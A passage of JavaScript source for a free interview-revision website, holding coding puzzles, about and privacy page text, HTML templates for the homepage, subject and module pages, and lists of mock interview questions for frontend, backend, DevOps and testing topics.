{q:'count is 0. What is it after one click?',code:"function onClick() {\n  setCount(count + 1);\n  setCount(count + 1);\n  setCount(count + 1);\n}",o:['0','1','3','It depends on timing'],a:1,e:'All three calls read the same snapshot, so each one sets 0 + 1. To add three, pass a function: setCount(c => c + 1).',l:'re-state',t:'state updates and batching'},
{q:'What colour is the text?',code:"<div class=\"card\"><p class=\"note\">Hi</p></div>\n\np.note  { color: blue }\n.card p { color: red }",o:['Blue','Red','Black','Purple'],a:1,e:'Both selectors have one class and one element, so their specificity is equal. The later rule wins.',l:'css-cascade',t:'the cascade'},
{q:'What does this print in Python?',code:'def add(item, items=[]):\n    items.append(item)\n    return items\n\nadd(1)\nprint(add(2))',o:['[2]','[1, 2]','[1]','An error'],a:1,e:'The default list is created once, when the function is defined. Both calls add to the same list.',l:'py-basics',t:'Python names and objects'},
{q:'What does this print in Node.js (CommonJS)?',code:"setTimeout(() => console.log('A'));\nPromise.resolve()\n  .then(() => console.log('B'));\nprocess.nextTick(() => console.log('C'));\nconsole.log('D');",o:['D B C A','D C B A','C D B A','D A C B'],a:1,e:'Sync code first (D). Then the nextTick queue (C), then promises (B), and timers last (A).',l:'nd-loop',t:'the Node.js event loop'},
{q:'A container stops with exit code 137. What’s the most likely reason?',code:"$ docker ps -a\nNAME   STATUS\napi    Exited (137) 5 seconds ago",o:['Command not found','Out of memory','A normal stop','Wrong architecture'],a:1,e:'137 is 128 + 9, so the process was killed with SIGKILL. Usually it used more memory than its limit.',l:'dk-trouble',t:'Docker exit codes'},
{q:'A field accepts ages from 18 to 60. Which four values find the most bugs?',code:"if (age > 18 && age <= 60) {\n  accept();\n}",o:['10, 30, 50, 70','17, 18, 60, 61','18, 30, 45, 60','0, 1, 99, 100'],a:1,e:'Mistakes sit at the edges. Here 18 is refused by mistake, because of > instead of >=, and only a test with exactly 18 shows it.',l:'mt-design',t:'Test design'}];
const PAGES={
'mock-interview':{h:'Mock interview',title:'Free Mock Interview with Voice: Junior to Senior',desc:'A timed mock interview in your browser: pick your level and topics, hear each question, answer by voice, and see how close you were and how you spoke.',html:`
<p>Spoken questions, spoken answers, and your results at the end: how close each answer was to ours, and how you sounded.</p>`},
about:{h:'About Interview Revision',title:'About Interview Revision',desc:'What Interview Revision is, why it exists, and how its lessons are written and checked.',html:`
<p>Interview Revision is a free site for revising frontend, backend, DevOps and software testing before an interview, or for filling the gaps in what you already know. There’s no sign-up and there are no ads.</p>
<h3>Why it exists</h3>
<p>Revising for an interview usually means jumping between documentation, videos and long lists of questions. This site puts it in one place: each lesson explains how something works, lets you see it happen, and then asks what an interviewer would ask.</p>
<h3>How the lessons are made</h3>
<p>The lessons are written with the help of AI. The live playgrounds and the main code examples are tested by running them, and topics that change quickly are looked up before they’re published. Mistakes can still get through, so if something matters for your work, check the official docs too.</p>`},
privacy:{h:'Privacy',title:'Privacy · Interview Revision',desc:'What Interview Revision stores in your browser, what Google Analytics collects, and how to opt out.',html:`
<p>You can use this site without an account, and it never asks for your name or email. Last updated on 19 December 2026.</p>
<h3>What stays in your browser</h3>
<p>Your quiz scores, flashcard marks, theme, chosen plan, the lessons you’ve opened and the mock interview questions you want to review are saved in your browser’s local storage. They aren’t sent anywhere. Clearing the site’s data in your browser removes them.</p>
<h3>Your voice in the mock interview</h3>
<p>The mock interview uses your microphone only while you answer, and only if you allow it. Your browser turns the speech into text. Some browsers, such as Chrome, send the audio to their own speech service to do this, under that company’s privacy policy. Your pace, pauses, tone and volume are measured on your device. This site doesn’t receive, record or keep your voice or your answers, only the scores of your last interviews are saved in your browser. You can also type your answers and leave the microphone off.</p>
<h3>Analytics</h3>
<p>The site uses Google Analytics to see which lessons are read and what needs improving. It sets cookies and collects information such as the pages you open, your approximate location, and your device and browser type. Google processes this data under its <a href="https://policies.google.com/privacy" target="_blank" rel="noopener">privacy policy</a>.</p>
<p>To opt out, block cookies for this site, use a content blocker, or install Google’s <a href="https://tools.google.com/dlpage/gaoptout" target="_blank" rel="noopener">opt-out add-on</a>. Everything here still works.</p>
<h3>Other services</h3>
<p>The site is hosted on GitHub Pages, and loads code libraries from cdnjs. If you run a Python example, your browser also downloads Python from jsDelivr. The code then runs on your own device. Like any web server, these services receive your IP address when your browser asks them for a file.</p>`}};

// Homepage templates, shared by the app and the pre-rendered page, so nothing moves when the app starts.
// x: {M, H (id to link), MC (module colour), esc, vis (opened lesson ids), last (lesson to continue), sc (quiz scores), plan}
const hCount=m=>m.secs.reduce((t,s)=>t+(s.iq||[]).length,0);
const hFind=(x,id)=>{for(const m of x.M){const s=m.secs.find(y=>y.id===id);if(s)return{m,s};}return null;};
function puzzleHTML(x,p,pick){const e=x.esc;
  return `<p class="pz-q">${e(p.q)}</p><pre class="nocopy"><code>${e(p.code)}</code></pre><div class="pz-o">${p.o.map((o,k)=>`<button data-k="${k}"${pick!=null?' disabled':''} class="${pick==null?'':k===p.a?'right':k===pick?'wrong':''}">${e(o)}</button>`).join('')}</div>${pick==null?'':`<p class="pz-e"><b>${pick===p.a?'Correct.':'Not quite. The answer is '+e(p.o[p.a])+'.'}</b> ${e(p.e)}</p>`}<div class="pz-f">${pick==null?'<span>A typical interview question. Pick an answer.</span>':`<a href="${x.H(p.l)}">Read about ${e(p.t)}</a>`}<button data-next>${pick==null?'Skip':'Next question'}</button></div>`;}
function planHTML(x,p){
  return `<p class="pl-note">${p.note}</p><ol class="pl-days${p.days.length>3?' many':''}">${p.days.map(([t,ids],i)=>`<li><h3><span><span class="vh">Day </span>${i+1}</span>${x.esc(t)}</h3><ul>${ids.map(id=>{const f=hFind(x,id),o=x.vis.includes(id);return f?`<li><a href="${x.H(id)}" style="--mc:${x.MC(f.m.id)}"${o?' class="seen"':''}>${x.esc(f.s.h)}${o?'<span class="vh"> (opened)</span>':''}</a></li>`:''}).join('')}</ul></li>`).join('')}</ol>`;}
const trackStats=(x,t)=>{const ms=t.groups.flatMap(g=>g[2]).map(id=>x.M.find(m=>m.id===id));return{ms,n:ms.reduce((a,m)=>a+m.secs.length,0),q:ms.reduce((a,m)=>a+hCount(m),0),o:ms.reduce((a,m)=>a+m.secs.filter(s=>x.vis.includes(s.id)).length,0)};};
const nf=n=>n.toLocaleString('en-IN');
// Links in the top bar. cur is the subject you're in.
const navHTML=(H,cur)=>TRACKS.map(t=>`<a href="${H(t.id)}"${t.id===cur?' aria-current="true"':''}>${t.title}</a>`).join('')+`<a class="nv-c" href="${H('practice')}"${/^practice/.test(cur)?' aria-current="page"':''}>${CODESVG}Practice</a><a class="nv-m" href="${H('mock-interview')}"${/mock-interview$/.test(cur)?' aria-current="page"':''}>${MICSVG}Mock interview</a>`;
// Homepage: one row per subject, with every topic one click away.
const tpLink=(x,id,t)=>`<li><a href="${x.H(id)}" style="--mc:${x.MC(id)}">${x.esc(t)}</a></li>`;
const ARR='<svg viewBox="0 0 24 24" aria-hidden="true"><path d="M5 12h14M13 6l6 6-6 6" fill="none" stroke="currentColor" stroke-width="2.2" stroke-linecap="round" stroke-linejoin="round"/></svg>';
// The spectrum: one bar per topic in colour order, as tall as the topic has lessons. Each bar is a link.
const hueOf=c=>{const [r,g,b]=[1,3,5].map(i=>parseInt(c.slice(i,i+2),16)),a=Math.max(r,g,b),d=a-Math.min(r,g,b)||1,h=a===r?(g-b)/d:a===g?2+(b-r)/d:4+(r-g)/d;return (h*60+388)%360;};
const byHue=(x,ms)=>[...ms].sort((a,b)=>hueOf(x.MC(a.id))-hueOf(x.MC(b.id)));
function specHTML(x,ms,label){const n=ms.map(m=>m.secs.length),lo=Math.min(...n),hi=Math.max(...n);
  return `<nav class="spec${ms.length<13?' few':ms.length<20?' mid':''}" aria-label="${label}"><ul>${byHue(x,ms).map(m=>`<li style="--mc:${x.MC(m.id)};--h:${((m.secs.length-lo)/(hi-lo||1)).toFixed(2)}"><a href="${x.H(m.id)}"><b>${x.esc(m.title)}</b><span>${m.secs.length} lessons</span></a></li>`).join('')}</ul></nav>`;}
const bandHTML=x=>`<div class="mspec" aria-hidden="true">${byHue(x,x.M).map(m=>`<i style="background:${x.MC(m.id)}"></i>`).join('')}</div>`;
function rowHTML(x,t){const{ms,n,q,o}=trackStats(x,t),ps=PLANS.filter(p=>planTrack(p)===t.id);
  return `<li class="sj" id="s-${t.id}"><div class="sj-h"><h3><a href="${x.H(t.id)}">${x.esc(t.title)}</a></h3><p class="sj-n">${o?`You’ve opened <b>${o} of ${n}</b> lessons`:`${n} lessons, ${nf(q)} questions`}</p></div>
  <div class="sj-b"><ul class="sj-t" aria-label="${x.esc(t.title)} topics">${ms.map(m=>tpLink(x,m.id,m.title)).join('')}</ul><p class="sj-p">${ps.map(p=>`<a href="${x.H(t.id)}#plans" data-planlink="${p.id}">${p.link||p.tab}</a>`).join('')}</p></div><a class="sj-go" href="${x.H(t.id)}" aria-label="Open ${x.esc(t.title)}">${ARR}</a></li>`;}
const soonHTML=(x,t)=>`<li class="sj soon"><div class="sj-h"><h3>${x.esc(t.title)}</h3><p>${x.esc(t.lead)}</p><p class="sj-n">Planned</p></div><div class="sj-b"><ul class="sj-t">${t.topics.map(n=>`<li><span>${x.esc(n)}</span></li>`).join('')}</ul></div></li>`;
const listAnd=a=>a.join(', ').replace(/, ([^,]*)$/,' and $1');
// Homepage demo: the event loop, one step at a time.
const DEMO=[
{l:0,s:["console.log('A')"],m:[],t:[],o:'A',n:'Normal code runs at once, so A is logged first.'},
{l:1,s:['setTimeout(…)'],m:[],t:["() => log('B')"],o:'A',n:'The timer’s function has to wait in the task queue.'},
{l:2,s:['Promise.then(…)'],m:["() => log('C')"],t:["() => log('B')"],o:'A',n:'The promise’s function waits in the microtask queue.'},
{l:3,s:["console.log('D')"],m:["() => log('C')"],t:["() => log('B')"],o:'A D',n:'The last line is normal code too, so D comes before both of them.'},
{l:-1,s:["() => log('C')"],m:[],t:["() => log('B')"],o:'A D C',n:'The stack is empty. Microtasks always go before the next task.'},
{l:-1,s:["() => log('B')"],m:[],t:[],o:'A D C B',n:'The timer’s task runs last, even with a delay of 0.'}];
function demoHTML(x,i){const e=x.esc,d=DEMO[i],box=(t,a,c)=>`<div class="dm-b ${c}"><h4>${t}</h4>${a.map(y=>`<code>${e(y)}</code>`).join('')||'<span>Empty</span>'}</div>`;
  return `<pre class="nocopy dm-c"><code>${["console.log('A');","setTimeout(() => log('B'), 0);","Promise.resolve().then(() => log('C'));","console.log('D');"].map((y,k)=>`<span${k===d.l?' class="on"':''}>${e(y)}</span>`).join('')}</code></pre>
  <div class="dm-q">${box('Call stack',d.s,'st')}${box('Microtasks',d.m,'mi')}${box('Tasks',d.t,'ta')}</div><p class="dm-o">Console <b>${d.o}</b></p><p class="dm-n">${d.n}</p>
  <div class="dm-f"><button class="btn" data-dm="${i-1}"${i?'':' disabled'}>Previous</button><button class="btn pri" data-dm="${(i+1)%DEMO.length}">${i<DEMO.length-1?'Next step':'Start again'}</button><span>Step ${i+1} of ${DEMO.length}</span></div>`;}
const WAVE=[.12,.2,.34,.2,.5,.3,.66,.42,.8,.36,.92,.6,.82,.44,.3,.7,1,.74,1,.6,.78,.4,.94,.62,.74,.3,.46,.82,.5,.9,.36,.6,.26,.44,.18,.12];
const waveHTML=(x,n)=>{const c=byHue(x,x.M);return `<div class="wave" aria-hidden="true">${WAVE.map((h,i)=>`<i style="--k:${h};--mc:${x.MC(c[Math.floor(i*c.length/WAVE.length)].id)}"></i>`).join('')}</div>`;};
const MICSVG='<svg viewBox="0 0 24 24" aria-hidden="true"><rect x="9" y="3" width="6" height="11" rx="3" fill="currentColor"/><path d="M5.5 11.5a6.5 6.5 0 0 0 13 0M12 18v3.2" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round"/></svg>';
function homeHTML(x){const total=x.M.reduce((t,m)=>t+m.secs.length,0),qs=x.M.reduce((t,m)=>t+hCount(m),0),last=x.last&&hFind(x,x.last);
  return `<section class="hero"><div class="hero-in"><div class="h-text"><h1>Revise for your next interview</h1>
  <p class="lead">${total} visual lessons and ${nf(qs)} interview questions with answers for ${listAnd(TRACKS.map(t=>t.title==='DevOps'?t.title:t.title.toLowerCase()))}. Then practice out loud in a mock interview that listens to you. Free, with no sign-up.</p>
  <div class="hero-actions">${last?`<a class="cta" href="${x.H(last.s.id)}">Continue: ${x.esc(last.s.h)}</a>`:`<a class="cta" href="#subjects" data-go="subjects">Choose your subject</a>`}</div></div>
  <section class="hm" aria-labelledby="hm-t">${waveHTML(x)}<div class="hm-g"><h2 id="hm-t">Mock interview with your voice</h2><p class="hm-q"><span>The interviewer asks</span>Why should a container not run as root?</p><p class="hm-y"><span class="hm-m">${MICSVG}</span><span>Then it’s your turn to speak</span></p><p class="hm-l">Pick your level to start</p><div class="hm-b"><button data-ivl="j">Junior</button><button data-ivl="m">Mid-level</button><button data-ivl="s">Senior</button></div></div></section></div>
  ${specHTML(x,x.M,'All topics')}</section>
  <section class="h-sec" id="subjects"><h2>What’s your interview about?</h2><ul class="sjs">${TRACKS.map(t=>rowHTML(x,t)).join('')}${SOON.map(t=>soonHTML(x,t)).join('')}</ul></section>
  <section class="h-mock" id="practice">${waveHTML(x)}<a class="h-mic" href="${x.H('mock-interview')}" aria-label="Open the mock interview">${MICSVG}</a><h2>Say your answers out loud</h2><p>You know more than you can say under pressure. The mock interview asks each question aloud, listens to your answer, and tells you what to work on.</p>
  <div class="hx"><div class="gl hx-s"><p class="hx-e">Example result</p><p class="hx-n">72%</p><p>average match with our answers</p></div><div class="gl"><h3>Every answer, checked</h3><ul class="hx-p"><li>Shares the host’s kernel</li><li>Root inside can become root outside</li><li class="no">Set a user in the Dockerfile</li></ul></div><div class="gl"><h3>How you sounded</h3><dl class="hx-v"><div><dt>Pace</dt><dd>142 words a minute</dd></div><div><dt>Filler words</dt><dd>3</dd></div><div><dt>Longest pause</dt><dd>1.8 s</dd></div></dl></div></div>
  <a class="cta hx-c" href="${x.H('mock-interview')}">Start a mock interview</a><h3 class="hx-t">Or go straight to your topic</h3>${mockLinks(x)}</section>
  <section class="h-sec h-how"><h2>How a lesson works</h2><div class="hw"><ol><li><b>Why it matters</b></li><li><b>Mental model</b></li><li class="on"><b>Animated visual</b><span>Step through what really happens. This one is from the <a href="${x.H('js-loop')}">event loop lesson</a>.</span></li><li><b>Live playground</b></li><li><b>Check yourself</b></li><li><b>Interview questions</b></li></ol><div class="dm" id="dm">${demoHTML(x,0)}</div></div></section>
  <section class="h-sec"><h2>More ways to practice</h2><div class="pz-w"><div class="pz" id="pz" aria-live="polite">${puzzleHTML(x,PUZZLES[0],null)}</div><ul class="pr">
  <li><h3><a href="${x.H('scenarios')}">Real-world scenarios</a></h3><p>A blank page after a release, a customer charged twice, a deadline that doesn’t fit. Explain what you’d do.</p></li>
  <li><h3>Predict the output</h3><p>Short snippets that test what you really know, for <a href="${x.H('js-output')}">JavaScript</a>, <a href="${x.H('re-output')}">React</a>, <a href="${x.H('nd-output')}">Node.js</a> and <a href="${x.H('py-output')}">Python</a>.</p></li></ul></div>
  ${Object.keys(x.sc).length?'<p style="margin:28px 0 0"><button class="btn" id="resetall">Reset all quiz scores</button></p>':''}</section>`;}

// Subject page: topics in learning order, then the revision plans.
const planFor=(t,id)=>{const ps=PLANS.filter(p=>planTrack(p)===t.id);return ps.find(p=>p.id===id)||ps[0];};
const planTabs=(t,plan)=>PLANS.filter(p=>planTrack(p)===t.id).map(p=>`<button data-plan="${p.id}" aria-pressed="${p===plan}">${p.tab}</button>`).join('');
const cellsHTML=(x,m)=>`<span class="lcells" aria-hidden="true">${m.secs.map(y=>`<i${x.vis.includes(y.id)?' class="on"':''}></i>`).join('')}</span>`;
function subjectHTML(x,t){const e=x.esc,{ms,n,q,o}=trackStats(x,t),plan=planFor(t,x.plan),last=x.last&&hFind(x,x.last),go=last&&ms.includes(last.m)?last.s:null;
  return `<header class="sub-h"><nav class="crumbs" aria-label="Breadcrumb"><a href="${x.H('home')}">Home</a><span>/</span><span>${e(t.title)}</span></nav><div class="sub-i"><h1>${e(t.title)} <small>interview preparation</small></h1><div><p class="lead">${e(t.lead)}</p>
  <p class="tk-n">${o?`You’ve opened <b>${o} of ${n}</b> lessons`:`${ms.length} topics, ${n} lessons, ${nf(q)} questions`}</p>
  <div class="hero-actions"><a class="cta" href="${x.H((go||ms[0].secs[0]).id)}">${go?'Continue: ':'Start: '}${e((go||ms[0].secs[0]).h)}</a><a class="cta ghost" href="${x.H(MOCKS.find(k=>k.track===t.id).id)}">${MICSVG}Mock interview</a>${plan?`<a class="cta ghost" href="#plans" data-go="plans">Follow a plan</a>`:''}</div></div></div>${specHTML(x,ms,t.title+' topics')}</header>
  <section class="h-sec subj" id="topics"><h2 class="vh">Topics</h2>
  ${t.groups.map(([g,s,ids])=>`<div class="tg"><div class="tg-h"><h3>${g}</h3><p>${s}</p></div><ul>${ids.map(id=>{const m=x.M.find(y=>y.id===id);return `<li style="--mc:${x.MC(id)}"><h4><a href="${x.H(id)}">${e(m.title)}</a></h4><p>${e(m.meta)}</p><div class="tl"><p><a href="${x.H(id)}" aria-label="${e(m.title)}: ${m.secs.length} lessons">${m.secs.length} lessons</a><a href="${x.H('questions-'+id)}" aria-label="${e(m.title)}: ${hCount(m)} questions">${hCount(m)} questions</a>${x.sc[id]!=null?`<span>Quiz best ${x.sc[id]}/${m.quiz.length}</span>`:''}</p>${cellsHTML(x,m)}</div></li>`}).join('')}</ul></div>`).join('')}</section>
  ${plan?`<section class="h-band" id="plans"><div class="h-sec"><div class="pl-h"><h2>Short on time? Follow a plan</h2><div class="pl-tabs" id="pltabs" role="group" aria-label="Revision plan">${planTabs(t,plan)}</div></div><div id="planbox">${planHTML(x,plan)}</div></div></section>`:''}`;}

// Module overview page, shared by the app and the pre-rendered page. x is the same object the homepage uses.
const firstSentence=h=>{const t=String(h||'').replace(/<\/?(code|b|i|em|strong|span|a)[^>]*>/g,'').replace(/<[^>]+>/g,' ').replace(/&lt;/g,'<').replace(/&gt;/g,'>').replace(/&quot;/g,'"').replace(/&amp;/g,'&').replace(/\s+/g,' ').trim();const m=t.match(/^.+?[.!?](?=["”)]?\s+["“A-Z\d]|["”)]?$)["”)]?/);return (m?m[0]:t).trim();};
function moduleHTML(x,m){
  const e=x.esc,T=trackOf(m.id),{prev,next}=trackMods(x.M,m),seen=m.secs.filter(s=>x.vis.includes(s.id)).length,un=s=>!x.vis.includes(s.id),lastSeen=m.secs.reduce((a,s,k)=>un(s)?a:k,-1),go=m.secs.slice(lastSeen+1).find(un)||m.secs.find(un)||m.secs[0],sc=x.sc[m.id];
  const w=Math.max(...m.title.split(/[\s-]/).map(y=>y.length),7);
  return `<header class="mhead"><nav class="crumbs" aria-label="Breadcrumb"><a href="${x.H('home')}">Home</a><span>/</span><a href="${x.H(T.id)}">${e(T.title)}</a><span>/</span><span>${e(m.title)}</span></nav><h1 style="--w:${w}"${/[\s-]/.test(m.title)?' class="two"':''}>${e(m.title)}</h1><p class="lead">${e(m.lead)}</p>
  <div class="mh-f"><a class="cta" href="${x.H(go.id)}">${seen&&seen<m.secs.length?'Continue: ':'Start: '}${e(go.h)}</a>
  <a class="cta ghost" href="${x.H(mockUrl(m.id))}" data-mock="${m.id}">${MICSVG}Mock interview</a>
  <ul class="mtools"><li><a href="${x.H('questions-'+m.id)}">${hCount(m)} interview questions</a></li><li><a href="${x.H('quiz-'+m.id)}">Quiz${sc!=null?`, best ${sc}/${m.quiz.length}`:''}</a></li>${m.cards&&m.cards.length?`<li><a href="${x.H('cards-'+m.id)}">${m.cards.length} flashcards</a></li>`:''}</ul></div></header>
  <div class="mparts"><div class="mp-h">${cellsHTML(x,m)}<p>${seen?`${seen} of ${m.secs.length} lessons opened`:`${m.secs.length} lessons in ${m.groups.length} ${m.groups.length===1?'part':'parts'}`}</p></div>
  ${m.groups.map(([g,ls])=>`<section class="mp"><h2>${e(g)}</h2><ol start="${m.secs.indexOf(ls[0])+1}">${ls.map(s=>`<li${x.vis.includes(s.id)?' class="seen"':''}><a href="${x.H(s.id)}"><i aria-hidden="true">${m.secs.indexOf(s)+1}</i><b>${e(s.h)}${x.vis.includes(s.id)?'<span class="vh"> (opened)</span>':''}</b><span>${e(firstSentence(s.why||s.body))}</span></a></li>`).join('')}</ol></section>`).join('')}</div>
  <nav class="pnav" aria-label="Module navigation">${prev?`<a href="${x.H(prev.id)}"><span>Previous topic</span><b>${e(prev.title)}</b></a>`:`<a href="${x.H(T.id)}"><span>Back to</span><b>${e(T.title)}</b></a>`}${next?`<a href="${x.H(next.id)}"><span>Next topic</span><b>${e(next.title)}</b></a>`:`<a href="${x.H(T.id)}"><span>Back to</span><b>${e(T.title)}</b></a>`}</nav>`;}

// The kind of page an address shows. The design hangs on it: body[data-page].
const kindOf=(M,id)=>id==='home'?'home':/^practice(-|$)/.test(id)?'code':TRACKS.some(t=>t.id===id)?'subject':M.some(m=>m.id===id)?'topic':PAGES[id]&&PAGES[id].mock?'mock':PAGES[id]?'info':/^questions-/.test(id)?'questions':/^(quiz|cards)-/.test(id)?'drill':'lesson';

const footer=(link,id)=>`<footer class="foot"><p><b>Interview Revision</b> Free to use, with no sign-up.</p><nav aria-label="Site"><a href="${link('mock-interview')}">Free mock interview</a><a href="${link('practice')}">Online compiler</a>${id==='practice'?'':`<a href="${link('practice-problems')}">Coding problems</a>`}<a href="${link('about')}">About</a><a href="${link('privacy')}">Privacy</a></nav></footer>`;
const MOCK_Q={"frontend-mock-interview":[["j","What does the DOCTYPE actually do?","html-head"],["j","What does !important do, and when is it acceptable?","css-cascade"],["j","What are the primitive types in JavaScript?","js-types"],["j","What happens during DNS lookup?","br-nav"],["m","Why does <p><div></div></p> cause a hydration error in React?","html-parse"],["m","What does :has() enable?","css-selectors"],["m","What is the temporal dead zone and why does it exist?","js-scope"],["m","Which HTTP methods are idempotent and why does it matter?","br-net"],["s","How would you test accessibility in CI and manually?","html-a11yp"],["s","How do design tokens fit into a design system?","css-arch"],["s","What does Reflect add when you use a Proxy?","js-meta"],["s","What is layer promotion, and can it go wrong?","br-render"]],"backend-mock-interview":[["j","Is Node.js single-threaded?","nd-arch"],["j","What is express.Router for?","ex-app"],["j","Why is a mutable default argument a problem?","py-basics"],["j","What does the lockfile do?","nd-modules"],["m","How do you limit concurrency?","nd-async"],["m","How do you write a middleware with options?","ex-middleware"],["m","What can be a dictionary key?","py-collections"],["m","What are streams and why use them?","nd-streams"],["s","How do you find out that the event loop is blocked?","nd-loop"],["s","How would you speed up a slow Python script?","py-memory"],["s","What must you change to run several instances?","nd-scale"],["s","How do you prevent overselling?","py-db"]],"devops-mock-interview":[["j","What does chmod 644 mean?","lx-files"],["j","How do containers talk to each other?","dk-run"],["j","What's the structure of a workflow?","ci-actions"],["j","What does the kubelet do?","k8-arch"],["m","What is a zombie process?","lx-proc"],["m","Which Linux features make containers possible?","dk-what"],["m","Why \"build once, deploy many\"?","ci-pipeline"],["m","What is a DaemonSet for?","k8-work"],["s","How do you decide that a canary is bad?","ci-deploy"],["s","Would you run a database in Kubernetes?","k8-config"],["s","How do you move traffic from one region to another?","aw-edge"],["s","How do you secure a CI/CD pipeline?","ci-secure"]],"qa-mock-interview":[["j","What does \"tests wear out\" mean?","mt-basics"],["j","What do you check in an API test?","ap-basics"],["j","How do you find duplicates?","sq-select"],["j","How does Selenium work?","sl-core"],["m","What is pairwise testing?","mt-design"],["m","How do you run Postman tests in CI?","ap-postman"],["m","How do you get the newest order for each customer?","sq-joins"],["m","What causes a StaleElementReferenceException?","sl-waits"],["s","What is a breaking change?","ap-adv"]],"javascript-mock-interview":[["j","What are the primitive types in JavaScript?","js-types"],["j","What is an IIFE, and do we still need it?","js-scope"],["j","What are the differences between arrow functions and regular functions?","js-funcs"],["j","Which array methods mutate and which return new arrays?","js-objects"],["m","What are the rules that determine this?","js-this"],["m","What does class syntax give you beyond constructor functions?","js-classes"],["m","How does async/await relate to the event loop?","js-loop"],["m","What is the difference between returning and awaiting a promise inside try?","js-async"],["s","What does Reflect add when you use a Proxy?","js-meta"],["s","Why add jitter to exponential backoff?","js-asyncpat"],["s","How do you find a memory leak?","js-memory"],["s","How do you deduplicate concurrent identical requests?","js-asyncpat"]],"react-mock-interview":[["j","What is JSX and what does it compile to?","re-jsx"],["j","What is the Virtual DOM, really?","re-phases"],["j","Why doesn’t state update immediately after calling the setter?","re-state"],["j","Why does React need keys in lists?","re-keys"],["m","When does a React component re-render?","re-rerender"],["m","How would you debug a slow React page?","re-perf"],["m","What is a stale closure in React and how do you fix it?","re-hooks"],["m","What is useSyncExternalStore for?","re-morehooks"],["s","What’s your testing strategy for a React app?","re-testing"],["s","Why can't the commit phase be interrupted?","re-fiber"],["s","What would you check when upgrading a large app to React 19?","re-react19"],["s","How do you handle a chunk that fails to load?","re-suspense"]],"angular-mock-interview":[["j","What is a component in Angular?","ng-basics"],["j","How do components communicate in Angular?","ng-comm"],["j","What kinds of directives are there?","ng-directives"],["j","When does ngOnChanges run?","ng-lifecycle"],["m","When should you use effect?","ng-signals"],["m","How does change detection work in Angular?","ng-cd"],["m","How does hierarchical injection work?","ng-di"],["m","How do you avoid memory leaks with observables?","ng-rxjs"],["s","How do you refresh an expired token?","ng-http"],["s","How would you improve a slow Angular app?","ng-perf"],["s","How would you upgrade an app from Angular 14 to the current version?","ng-upgrade"],["s","How would you find out why the bundle is large?","ng-cli"]],"nodejs-mock-interview":[["j","Is Node.js single-threaded?","nd-arch"],["j","What does the lockfile do?","nd-modules"],["j","What happens if a middleware doesn't call next()?","nd-express"],["j","What makes an API RESTful?","nd-rest"],["m","How do you limit concurrency?","nd-async"],["m","What are streams and why use them?","nd-streams"],["m","How do you handle a CPU-heavy task in an API?","nd-scale"],["m","How do you sign out a user who has a JWT?","nd-auth"],["s","How do you find out that the event loop is blocked?","nd-loop"],["s","How do you handle two users editing the same record?","nd-db"],["s","What is a cache stampede?","nd-cache"],["s","How do you debug a memory leak in Node?","nd-prod"]],"python-mock-interview":[["j","Why is a mutable default argument a problem?","py-basics"],["j","What are *args and **kwargs?","py-functions"],["j","What are dunder methods?","py-oop"],["j","What do else and finally do in a try statement?","py-errors"],["m","What can be a dictionary key?","py-collections"],["m","Why use functools.wraps?","py-decorators"],["m","How would you process a file larger than memory?","py-iter"],["m","How do you add types to an old codebase?","py-typing"],["s","How would you speed up a slow Python script?","py-memory"],["s","How do you prevent overselling?","py-db"],["s","How do you change a large table without downtime?","py-db"]],"kubernetes-mock-interview":[["j","What does the kubelet do?","k8-arch"],["j","How do you get YAML quickly?","k8-kubectl"],["j","Why do you need a Service?","k8-net"],["j","What does OOMKilled mean?","k8-health"],["m","What is a DaemonSet for?","k8-work"],["m","Are Kubernetes Secrets encrypted?","k8-config"],["m","What is a PodDisruptionBudget?","k8-scale"],["m","What is a service account?","k8-secure"],["s","How do you manage 50 apps?","k8-argo"],["s","When would you not use a service mesh?","k8-ops"],["s","How do you upgrade a cluster?","k8-upgrade"],["s","Would you run a database in Kubernetes?","k8-config"]],"aws-mock-interview":[["m","How does AWS evaluate permissions?","aw-iam"],["m","How does a server in a private subnet reach the internet?","aw-vpc"],["m","How do you reduce Lambda cold starts?","aw-compute"],["m","How do you raise the cache hit rate?","aw-edge"],["s","What is the saga pattern?","aw-serverless"],["s","How do you design a highly available web app on AWS?","aw-design"],["s","How do you move traffic from one region to another?","aw-edge"],["s","What happens if one zone fails?","aw-design"]],"selenium-mock-interview":[["j","How does Selenium work?","sl-core"],["j","Why is Thread.sleep bad?","sl-waits"],["j","How do you work with a frame?","sl-actions"],["j","Order of TestNG annotations?","sl-testng"],["m","How do you run 500 tests faster?","sl-grid"],["m","A test passes locally and fails in CI. What do you do?","sl-trouble"],["m","What causes a StaleElementReferenceException?","sl-waits"],["m","How do you reach elements in a shadow DOM?","sl-actions"]]};
// Mock interview pages: the main one, one for each subject, and one for each topic people look for most.
// Each entry becomes its own page with the interview set to those topics. Its sample questions come from mock_samples.js (made by samples_build.js).
const MOCKS=[
{id:'frontend-mock-interview',n:'Frontend',track:'frontend',mods:['html','css','js','browser','react'],title:'Frontend Mock Interview: Free Voice Practice Online',desc:'Take a free frontend mock interview with your voice: HTML, CSS, JavaScript, browser and React questions for junior to senior, with a score at the end.',
 p:'A frontend round moves fast between HTML, CSS, JavaScript, the browser and React. The hard part is explaining what you know in two minutes, without an editor in front of you.',
 tip:'Start each answer with one plain sentence that answers the question. Then explain how it works, and finish with a case where you used it.'},
{id:'backend-mock-interview',n:'Backend',track:'backend',mods:['nodejs','express','python'],title:'Backend Mock Interview: Free Voice Practice Online',desc:'Practice a backend mock interview out loud: Node.js, Express and Python questions for junior to senior, asked by voice, with a score for every answer.',
 p:'Backend interviewers want to hear how you think about errors, load and data, not only which framework you used. This interview mixes Node.js, Express and Python. Switch off the language you don’t use.',
 tip:'When you name a solution, say what it costs. “I’d add a cache, and then I have to decide when it goes stale” sounds like experience.'},
{id:'devops-mock-interview',n:'DevOps',track:'devops',mods:['linux','docker','cicd','kubernetes','aws'],title:'DevOps Mock Interview: Free Voice Practice Online',desc:'Free DevOps mock interview by voice: Linux, Docker, Kubernetes, CI/CD and AWS questions for junior to senior, with a timer and a score at the end.',
 p:'DevOps rounds are full of “what would you check first?”. You need a clear order in your head, and you need to be able to say it calmly while someone waits.',
 tip:'For troubleshooting questions, say the order first: what changed, what the logs say, then one layer at a time. The order matters more than the command.'},
{id:'qa-mock-interview',n:'QA and testing',track:'software-testing',mods:['manual-testing','api-testing','sql-testing','selenium'],title:'QA Mock Interview: Free Software Testing Practice',desc:'A free QA mock interview you answer by voice: manual testing, API, SQL and Selenium questions for testers and SDETs, from junior to senior.',
 p:'Testing interviews check how clearly you can describe a bug, a test case or a risk. That’s a speaking skill, so reading model answers only gets you half way.',
